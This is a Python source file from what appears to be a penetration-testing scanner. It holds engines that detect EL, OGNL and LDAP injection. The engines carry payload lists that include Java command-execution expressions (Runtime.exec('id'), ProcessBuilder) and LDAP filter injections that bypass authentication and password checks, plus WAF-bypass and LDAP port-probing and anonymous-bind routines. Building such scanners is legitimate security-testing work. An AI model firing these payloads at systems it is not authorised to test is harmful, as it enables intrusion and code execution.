# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/input_injection_engines.py
"""input_injection_engines —— 由 input_engines.py（input_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import asyncio
import time
import re
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import async_get, build_attack_url
from vulnclaw.engines.base import BaseEngine, is_server_output, find_signature_outside_payload
from typing import Dict, List, Optional, Tuple


class ELInjectionEngine(BaseEngine):
    """EL 表达式注入检测引擎"""

    name = "el_injection"
    description = "EL 表达式注入检测引擎"

    priority_params = [
        "el", "expr", "expression", "eval", "execute",
        "value", "data", "param", "config", "setting",
        "query", "search", "filter", "where", "order",
        "sort", "group", "by", "having", "limit"
    ]

    payloads = [
        ("${7*7}", "49", "基础算术"),
        ("#{7*7}", "49", "基础算术 #{}"),
        ("${7*'7'}", "7777777", "字符串乘法"),
        ("#{7*'7'}", "7777777", "字符串乘法 #{}"),
        ("${7 + 7}", "14", "加法"),
        ("${7 - 7}", "0", "减法"),
        ("${7 / 7}", "1", "除法"),
        ("${7 % 3}", "1", "取模"),
        ("${7 == 7}", "true", "布尔比较"),
        ("${7 != 7}", "false", "布尔比较"),
        ("${7 > 5}", "true", "大于"),
        ("${7 < 5}", "false", "小于"),
        ("${7 >= 7}", "true", "大于等于"),
        ("${7 <= 7}", "true", "小于等于"),

        ("${'test'.length()}", "4", "字符串长度"),
        ("${'test'.concat('ing')}", "testing", "字符串拼接"),
        ("${'test'.toUpperCase()}", "TEST", "转大写"),
        ("${'test'.toLowerCase()}", "test", "转小写"),
        ("${'test'.substring(0,2)}", "te", "截取"),
        ("${'test'.contains('es')}", "true", "包含"),
        ("${'test'.startsWith('te')}", "true", "以...开头"),
        ("${'test'.endsWith('st')}", "true", "以...结尾"),

        ("${true and true}", "true", "逻辑与"),
        ("${true or false}", "true", "逻辑或"),
        ("${not false}", "true", "逻辑非"),
        ("${!false}", "true", "逻辑非!"),

        ("${7 > 5 ? 'yes' : 'no'}", "yes", "三元运算符"),
        ("${7 < 5 ? 'yes' : 'no'}", "no", "三元运算符"),
        ("${empty ''}", "true", "空判断"),
        ("${empty 'test'}", "false", "空判断"),

        ("${pageContext.request.requestURI}", "test", "pageContext"),
        ("${param.x}", "test", "参数访问"),
        ("${header['User-Agent']}", "test", "头访问"),
        ("${cookie.JSESSIONID.value}", "test", "Cookie访问"),
        ("${applicationScope}", "test", "应用范围"),
        ("${sessionScope}", "test", "会话范围"),
        ("${requestScope}", "test", "请求范围"),

        ("${spring.application.name}", "test", "Spring应用名"),
        ("${spring.profiles.active}", "test", "Spring配置文件"),
        ("${server.port}", "test", "服务器端口"),
        ("${server.address}", "test", "服务器地址"),
        ("${server.servlet.context-path}", "test", "上下文路径"),
        ("${java.home}", "test", "Java安装目录"),
        ("${java.version}", "test", "Java版本"),
        ("${os.name}", "test", "操作系统"),
        ("${user.home}", "test", "用户主目录"),
        ("${user.name}", "test", "用户名"),
        ("${user.dir}", "test", "当前目录"),

        ("${''.getClass()}", "class", "获取类"),
        ("${''.getClass().forName('java.lang.Runtime')}", "Runtime", "加载类"),
        ("${''.getClass().forName('java.lang.Runtime').getRuntime()}", "Runtime", "获取Runtime"),
        ("${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}", "id", "命令执行"),
        ("${''.getClass().forName('java.lang.System').getProperty('os.name')}", "Windows", "系统属性"),

        ("${7*7}", "49", "标准EL"),
        ("${7 * 7}", "49", "带空格"),
        ("${7\t* 7}", "49", "带Tab"),
        ("${7\n* 7}", "49", "带换行"),
        ("${7\r* 7}", "49", "带回车"),
        ("${{7*7}}", "49", "双花括号"),
        ("#{7*7}", "49", "JSF表达式"),
        ("%{7*7}", "49", "Struts OGNL"),
    ]

    EL_INDICATORS = [
        "javax.el",
        "javax.servlet",
        "org.apache.el",
        "org.springframework",
        "el.Expression",
        "ELException",
        "ELContext",
        "ExpressionFactory",
        "MethodExpression",
        "ValueExpression",
        "StandardELContext",
        "StandardExpressionFactory",
        "ELProcessor",
        "ELManager",
        "ExpressionEvaluator",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        """
        检测 EL 表达式注入

        检测流程：
        1. 快速探测：判断参数是否可能用于 EL 表达式
        2. 逐个测试 Payload
        3. 检测响应中是否包含计算结果
        4. 尝试读取配置信息
        5. WAF 检测与绕过
        """
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)
        # 2026-11-16 lossless early-exit: honor the orchestration deadline so the
        # engine returns partial confirmed findings instead of being killed by
        # the bundle wait_for (270s sub-timeout was discarding everything).
        _deadline = kwargs.get('deadline')

        if not await self._is_el_target(url, param, normal_text, session):
            self.log_debug(f"参数 {param} 不像是 EL 表达式目标，跳过检测")
            return None

        payloads = self.reorder_payloads_by_param(param)

        if is_static:
            payloads = payloads[:10]


        # 2026-12-13 (R13-4 EL deadline determinism): legacy criterion was bare wall-clock
        # (time.monotonic() >= deadline); its cutoff drifted across rounds with bundle
        # semaphore wait and QPS throttling (observed 3/0/2 round-to-round variance).
        # New criterion: a DETERMINISTIC attempt cap (el_max_payload_attempts) decides
        # how many payloads run; the wall-clock deadline is kept only as a fallback and is
        # quantized to 100ms buckets so identical inputs yield identical cutoff points.
        # The criterion actually used is recorded in the finding's el_budget_criterion field.
        _attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _budget_criterion = (
            f"attempt_cap[{_attempt_cap}]"
            if _attempt_cap > 0 else "deadline_quantized_100ms"
        )

        for _payload_idx, (payload, expected, desc) in enumerate(payloads):
            if _attempt_cap > 0 and _payload_idx >= _attempt_cap:
                self.log_debug(
                    f"budget exhausted deterministically ({param}): "
                    f"{_payload_idx}/{_attempt_cap} payloads attempted"
                )
                break
            if (_attempt_cap <= 0 and _deadline_quant is not None
                    and time.monotonic() >= _deadline_quant):
                self.log_debug(
                    f"wall-clock budget exhausted (100ms-quantized, {param})"
                )
                break
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                waf_type = await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                # Historically read as 'response body' ⇒ Empty at non-echo endpoints (/ldap /cors /upload)
                if not is_server_output(status, text):
                    self.log_debug(f"非服务端响应 (status={status})，跳过 payload: {payload[:30]}")
                    continue

                # Fixed on 2026-09-21: A result string is 'newly appeared' only if it's **absent from the baseline**. The original implementation only judged...
                # Strip payload self-reflection (echo is not evaluated), and 'expected' must be a whole word for short phrases
                el_hit = self._el_result_confirmed(text, expected, payload, normal_text)
                if el_hit:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'EL表达式注入({desc})',
                        'engine_confidence': '高',
                        'evidence': f"响应中新出现 '{expected}'（{payload} 的计算结果，基线中不存在）",
                        'diff_ratio': 0.5,
                        'el_confirmed_by': 'response_body' if el_hit == 'arithmetic'
                        else 'response_body_word_boundary',
                        'el_budget_criterion': _budget_criterion,
                    }

                if self._has_el_error(self.strip_payload_reflection(text, payload)):
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'EL表达式注入-错误信息({desc})',
                        'engine_confidence': '中',
                        'evidence': f"检测到 EL 错误: {self._extract_el_error(text)}",
                        'diff_ratio': 0.5
                    }

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.2
                )
                if has_diff:
                    self.log_debug(
                        f"EL 参数 {param} 响应差异 {diff_ratio:.1%}，但无执行结果/EL 错误特征 "
                        f"→ 不产出（纯 diff 不是证据）"
                    )

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"EL 检测异常 {param}: {e}")

        return None

    async def _is_el_target(
        self,
        url: str,
        param: str,
        normal_text: str,
        session
    ) -> bool:
        """判断目标是否可能支持 EL 表达式"""
        el_params = ['el', 'expr', 'expression', 'eval', 'execute']
        if any(p in param.lower() for p in el_params):
            return True

        if normal_text:
            java_indicators = [
                'javax.servlet', 'org.apache', 'java.lang',
                '.jsp', '.do', '.action', '/spring', '/webapp',
                'JSESSIONID', 'j_spring_security',
            ]
            for indicator in java_indicators:
                if indicator in normal_text.lower():
                    return True

        return True

    # Discrimination threshold: whole word matching is required when 'expected' is shorter than this length (words like 'te'/'id'/'no' are naturally...)
    _EL_EXPECTED_MIN_WORD_LEN = 3

    def _el_result_confirmed(
        self,
        text: str,
        expected: str,
        payload: str,
        normal_text: str = "",
    ) -> str:
        """EL 求值结果的响应体确认。

        返回 False/'' = 未确认（不得出 finding）；否则返回本次确认依据的标签，
        供 finding 的结构化字段 `el_confirmed_by` 留痕（可审计：证据取自响应体）。

        三道判据（按强度递进，只收紧不放宽）：
        1. **剥离反射**：先去掉 payload 在正文里的各种编码形态（`strip_payload_reflection`）——
           服务端把 `${7 - 7}` 原样回显不构成"已求值"。
        2. **基线对比**：结果串必须不在基线里（沿用 2026-09-21 的口径）。
        3. **判别力**：expected 长于 `_EL_EXPECTED_MIN_WORD_LEN` 走子串；否则必须整词出现
           （正则 `(?<![A-Za-z0-9])expected(?![A-Za-z0-9])`），杜绝 'te' 命中 "filter"。
        """
        expected = str(expected or "")
        if not expected:
            return False

        body = self.strip_payload_reflection(text, payload)

        if expected not in body:
            return False
        if normal_text and expected in normal_text:
            return False

        if expected.isdigit():
            return 'arithmetic' if len(expected) >= 2 else False

        if len(expected) >= self._EL_EXPECTED_MIN_WORD_LEN:
            return 'arithmetic'

        if re.search(r"(?<![A-Za-z0-9])%s(?![A-Za-z0-9])" % re.escape(expected), body):
            return 'word_boundary'
        return False

    def _has_el_error(self, text: str) -> bool:
        """检测 EL 错误特征"""
        text_lower = text.lower()
        for indicator in self.EL_INDICATORS:
            if indicator.lower() in text_lower:
                return True
        return False

    def _extract_el_error(self, text: str) -> str:
        """提取 EL 错误信息"""
        lines = text.split('\n')
        for line in lines:
            for indicator in self.EL_INDICATORS:
                if indicator in line:
                    return line[:200]
        return text[:200]

    # ============================================================
    # ============================================================

    async def detect_ognl(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> Optional[Dict]:
        """
        检测 OGNL 表达式注入（Struts 2 应用）

        OGNL 使用 %{} 语法
        """
        ognl_payloads = [
            ("%{7*7}", "49", "OGNL算术"),
            ("%{new java.lang.ProcessBuilder('id').start()}", "id", "OGNL命令"),
            ("%{@java.lang.Runtime@getRuntime().exec('id')}", "id", "OGNL Runtime"),
        ]

        for payload, expected, desc in ognl_payloads:
            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)
                if isinstance(resp, tuple):
                    text = resp[1]
                else:
                    text = await resp.text()

                if expected in text and len(text) < 10000:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'OGNL表达式注入({desc})',
                        'engine_confidence': '高',
                        'evidence': f"响应中出现 '{expected}'（{payload} 的执行结果）",
                        'diff_ratio': 0.5
                    }
            except Exception:  # noqa: BLE001
                logger.debug("suppressed exception (engine audit)")

        return None


class LDAPEngine(BaseEngine):
    """LDAP 注入检测引擎"""

    name = "ldap"
    description = "LDAP 注入检测引擎"

    priority_params = [
        "user", "username", "login", "cn", "uid",
        "mail", "domain", "ou", "dc", "sn",
        "givenname", "displayname", "memberof",
        "employeeid", "department", "title",
        "email", "phone", "mobile",
    ]

    payloads = [
        ("*", "通配符-全部匹配"),
        ("*)", "通配符-闭合"),
        ("*)(uid=*", "通配符-任意uid"),
        ("*)(|(uid=*))", "通配符-OR"),

        ("*)(|(cn=admin))", "OR注入-admin"),
        ("*)(|(uid=admin))", "OR注入-uid"),
        ("*)(|(mail=admin@evil.com))", "OR注入-mail"),
        ("*)(&(uid=*)(|(cn=admin)))", "AND+OR注入"),
        ("*)(uid=*)(", "未闭合注入"),
        ("*)(uid=*))", "双括号注入"),
        ("*)(|(uid=*", "不完整注入"),

        ("admin*", "盲注-前缀"),
        ("*admin*", "盲注-包含"),
        ("*)(uid=a*)(|(uid=*", "盲注-字符遍历"),
        ("*)(uid=admin*)(|(uid=*", "盲注-前缀匹配"),

        ("*)(&(uid=admin)(cn=admin))", "布尔-AND"),
        ("*)(|(uid=admin)(uid=guest))", "布尔-OR"),
        ("*)(&(uid=admin)(!(cn=guest)))", "布尔-NOT"),

        ("admin\\", "反斜杠绕过"),
        ("admin\\*", "反斜杠+通配符"),
        ("admin\\00", "空字节绕过"),
        ("admin%00", "URL编码空字节"),
        ("admin%2a", "URL编码*"),
        ("admin%28%29", "URL编码括号"),

        ("*)(|(UID=admin))", "UID大写"),
        ("*)(|(Cn=admin))", "Cn大写"),
        ("*)(|(MAIL=admin))", "MAIL大写"),

        ("*)(|(cn=admin)(uid=admin)(mail=admin@evil.com))", "多属性OR"),
        ("*)(&(cn=admin)(uid=admin))", "多属性AND"),
        ("*)(&(cn=admin)(!(uid=guest)))", "多属性NOT"),

        ("*)(&(uid=*)(objectClass=*))", "objectClass通配"),
        ("*)(&(uid=*)(sn=*))", "sn通配"),
        ("*)(&(uid=*)(givenName=*))", "givenName通配"),
        ("*)(&(uid=*)(mail=*))", "mail通配"),

        ("admin)(|(password=*", "密码绕过"),
        ("admin)(|(userPassword=*", "userPassword绕过"),
        ("admin)(|(userpassword=*", "小写password绕过"),
        ("*)(|(userPassword=*", "任意用户密码绕过"),
    ]

    # See docs/records/incidents/2026-09-20-ldap-short-indicator-false-positive.md —— Short generic words like 'AD'/'other'/'busy' in the original table matched with 'indicator in text_lower' substring ⇒ Any text containing 'ad' would hit (practically, 'Bad status line' was reported as LDAP injection). Now only retain LDAP-specific features + paired error codes; short words are handled by '_has_ldap_error' word boundary processing.
    LDAP_ERROR_INDICATORS = [
        "ldap", "Active Directory", "directory service", "LDAPException",
        "javax.naming", "com.sun.jndi", "UnboundID",
        "Novell", "eDirectory", "OpenLDAP",
        "LDAP_ERROR",
        "invalid DN", "invalid search filter",
        "bad search filter",
        "entry not found",
        "continuation reference",
        "size limit exceeded", "time limit exceeded",
        "strong authentication required",
        "confidentiality required",
        "unwilling to perform",
        "result code",
    ]

    LDAP_PORTS = [389, 636, 3268, 3269]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        """
        检测 LDAP 注入漏洞

        检测流程：
        1. 快速探测：识别 LDAP 参数
        2. 逐个测试 Payload
        3. 检测 LDAP 错误特征
        4. 检测响应长度异常
        5. 端口探测（辅助）
        """
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)
        # 2026-11-16 lossless early-exit: honor the orchestration deadline so the
        # engine returns already-confirmed findings instead of being killed by
        # the bundle wait_for (270s sub-timeout was discarding everything).
        _deadline = kwargs.get('deadline')

        if not await self._is_ldap_param(url, param, session):
            self.log_debug(f"参数 {param} 不像是 LDAP 参数，跳过检测")
            return None

        payloads = self.reorder_payloads_by_param(param)

        if is_static:
            payloads = payloads[:10]


        # 2026-12-13 (R14-B2 LDAP deadline determinism): mirror the EL three-layer
        # budget (ELInjectionEngine.check). Legacy criterion was bare wall-clock
        # (time.monotonic() >= deadline); its cutoff drifted across rounds with bundle
        # semaphore wait and QPS throttling. New criterion: a deterministic attempt
        # cap (settings.el_max_payload_attempts, shared with EL - no LDAP-specific
        # settings key introduced this round) decides how many payloads run; the
        # wall-clock deadline stays only as a fallback and is quantized to 100ms
        # buckets so identical inputs yield identical cutoff points. The criterion
        # actually used is recorded in the finding's ldap_budget_criterion field.
        _attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _budget_criterion = (
            f"attempt_cap[{_attempt_cap}]"
            if _attempt_cap > 0 else "deadline_quantized_100ms"
        )

        for _loop_idx, (payload, desc) in enumerate(payloads):
            if _attempt_cap > 0 and _loop_idx >= _attempt_cap:
                self.log_debug(
                    f"LDAP budget exhausted deterministically ({param}): "
                    f"{_loop_idx}/{_attempt_cap} payloads attempted"
                )
                break
            if (_attempt_cap <= 0 and _deadline_quant is not None
                    and time.monotonic() >= _deadline_quant):
                self.log_debug(
                    f"LDAP wall-clock budget exhausted (100ms-quantized, {param})"
                )
                break
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)

                if isinstance(resp, tuple):
                    status = resp[0]
                    text = resp[1]
                else:
                    status = resp.status
                    text = await resp.text()

                # No server output for transmission/protocol failure (status<=0, body is '[REQUEST-FAILED] ...')
                # Skip error features and length difference judgment. Otherwise, the original exception text would be treated as 'server error echo'
                # (Practical test: A client parsing failure of 'Bad status line' was mistakenly reported as LDAP injection).
                if not status or int(status) <= 0 or str(text).lstrip().startswith("[REQUEST-FAILED]"):
                    continue

                waf_type = await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                if (self._has_ldap_error(text) and not self._has_ldap_error(normal_text)
                        and find_signature_outside_payload(text, self.LDAP_ERROR_INDICATORS, payload)
                        and re.search(
                            r"(?i)(exception|invalid\s+(dn|search\s+filter)|bad\s+search\s+filter|"
                            r"size\s+limit\s+exceeded|time\s+limit\s+exceeded|result\s+code|"
                            r"unwilling\s+to\s+perform|strong\s+authentication)", text)):
                    evidence = self._extract_ldap_error(text)
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'LDAP注入({desc})',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'evidence': evidence,
                        'ldap_budget_criterion': _budget_criterion,
                        'recommendation': '对用户输入进行 LDAP 过滤，使用安全查询函数'
                    }

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.2
                )
                if has_diff and len(text) > 500 and len(text) > len(normal_text) * 1.5:
                    self.log_debug(
                        f"LDAP 参数 {param} 响应长度异常变化 {diff_ratio:.1%}，"
                        f"无 LDAP 专有错误特征 -> 仅诊断，不产出疑似 finding"
                    )

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"LDAP 检测异常 {param}: {e}")

        return None

    # ============================================================
    # ============================================================

    async def _is_ldap_param(self, url: str, param: str, session) -> bool:
        """判断是否为 LDAP 参数"""
        param_lower = param.lower()
        for p in self.priority_params:
            if p in param_lower:
                return True

        url_lower = url.lower()
        ldap_keywords = ['ldap', 'auth', 'login', 'search', 'user', 'admin']
        if any(kw in url_lower for kw in ldap_keywords):
            return True

        return False

    def _has_ldap_error(self, text: str) -> bool:
        """检测 LDAP 错误特征。

        2026-09-20 两条硬约束（都是真扫误报的成因）：
          1. **请求失败文本不算响应**：`core.utils._http_request` 在传输/协议失败时会
             返回 `(0, "[REQUEST-FAILED] ...")` —— 那是异常原文，不是服务端输出，
             绝不能当错误特征证据（实测一次 "Bad status line" 客户端解析错误被误报成 LDAP 注入）。
          2. **短词走词边界**：`ad`/`dn`/`dc` 这类两字母串用 `\\b` 匹配，避免 "Bad"/"load" 误命中。
        """
        if not isinstance(text, str) or not text:
            return False
        if text.lstrip().startswith("[REQUEST-FAILED]"):
            return False
        text_lower = text.lower()
        for indicator in self.LDAP_ERROR_INDICATORS:
            ind = indicator.lower()
            if len(ind) <= 3:
                if re.search(r"\b%s\b" % re.escape(ind), text_lower):
                    return True
            elif ind in text_lower:
                return True
        return False

    def _extract_ldap_error(self, text: str) -> str:
        """提取 LDAP 错误信息"""
        lines = text.split('\n')
        for line in lines:
            for indicator in self.LDAP_ERROR_INDICATORS:
                if indicator in line:
                    return line[:200]

        for line in lines:
            if 'error' in line.lower() or 'exception' in line.lower():
                return line[:200]

        return text[:200]

    # ============================================================
    # ============================================================

    async def probe_ldap_ports(
        self,
        host: str,
        ports: List[int] = None
    ) -> List[Dict]:
        """
        探测 LDAP 端口

        参数:
            host: 目标主机
            ports: 要探测的端口列表

        返回:
            开放的 LDAP 端口列表
        """
        if ports is None:
            ports = self.LDAP_PORTS

        results = []

        for port in ports:
            try:
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(host, port),
                    timeout=3
                )

                try:
                    # 0x30 0x0c 0x02 0x01 0x01 0x60 0x07 0x02 0x01 0x03 0x04 0x00 0x80 0x00
                    bind_request = bytes.fromhex('300c020101600702010304008000')
                    writer.write(bind_request)
                    await writer.drain()

                    response = await asyncio.wait_for(reader.read(1024), timeout=3)

                    if response and len(response) > 0:
                        is_open = True
                    else:
                        is_open = True
                except Exception:  # noqa: BLE001
                    is_open = True

                writer.close()
                await writer.wait_closed()

                if is_open:
                    results.append({
                        'port': port,
                        'service': 'LDAP' if port == 389 else 'LDAPS' if port == 636 else 'LDAP-GC' if port == 3268 else 'LDAPS-GC' if port == 3269 else 'LDAP',
                        'accessible': True
                    })
                    logger.info(f"🔍 发现 LDAP 端口: {host}:{port}")

            except (asyncio.TimeoutError, ConnectionRefusedError, ConnectionResetError):
                logger.debug("suppressed exception (engine audit)")
            except Exception as e:  # noqa: BLE001
                self.log_debug(f"LDAP 端口探测失败 {port}: {e}")

        return results

    # ============================================================
    # ============================================================

    async def test_anonymous_bind(
        self,
        host: str,
        port: int = 389
    ) -> Optional[Dict]:
        """
        测试 LDAP 匿名绑定

        检测是否允许匿名访问
        """
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port),
                timeout=5
            )

            # 0x30 0x0c 0x02 0x01 0x01 0x60 0x07 0x02 0x01 0x03 0x04 0x00 0x80 0x00
            bind_request = bytes.fromhex('300c020101600702010304008000')
            writer.write(bind_request)
            await writer.drain()

            response = await asyncio.wait_for(reader.read(1024), timeout=5)
            writer.close()
            await writer.wait_closed()

            if response and len(response) > 5:
                if response[0] == 0x30 and response[2] == 0x02:
                    return {
                        'type': 'LDAP 匿名绑定允许',
                        'severity': 'Medium',
                        'evidence': f'LDAP {host}:{port} 允许匿名绑定',
                        'recommendation': '禁用 LDAP 匿名绑定'
                    }

        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return None


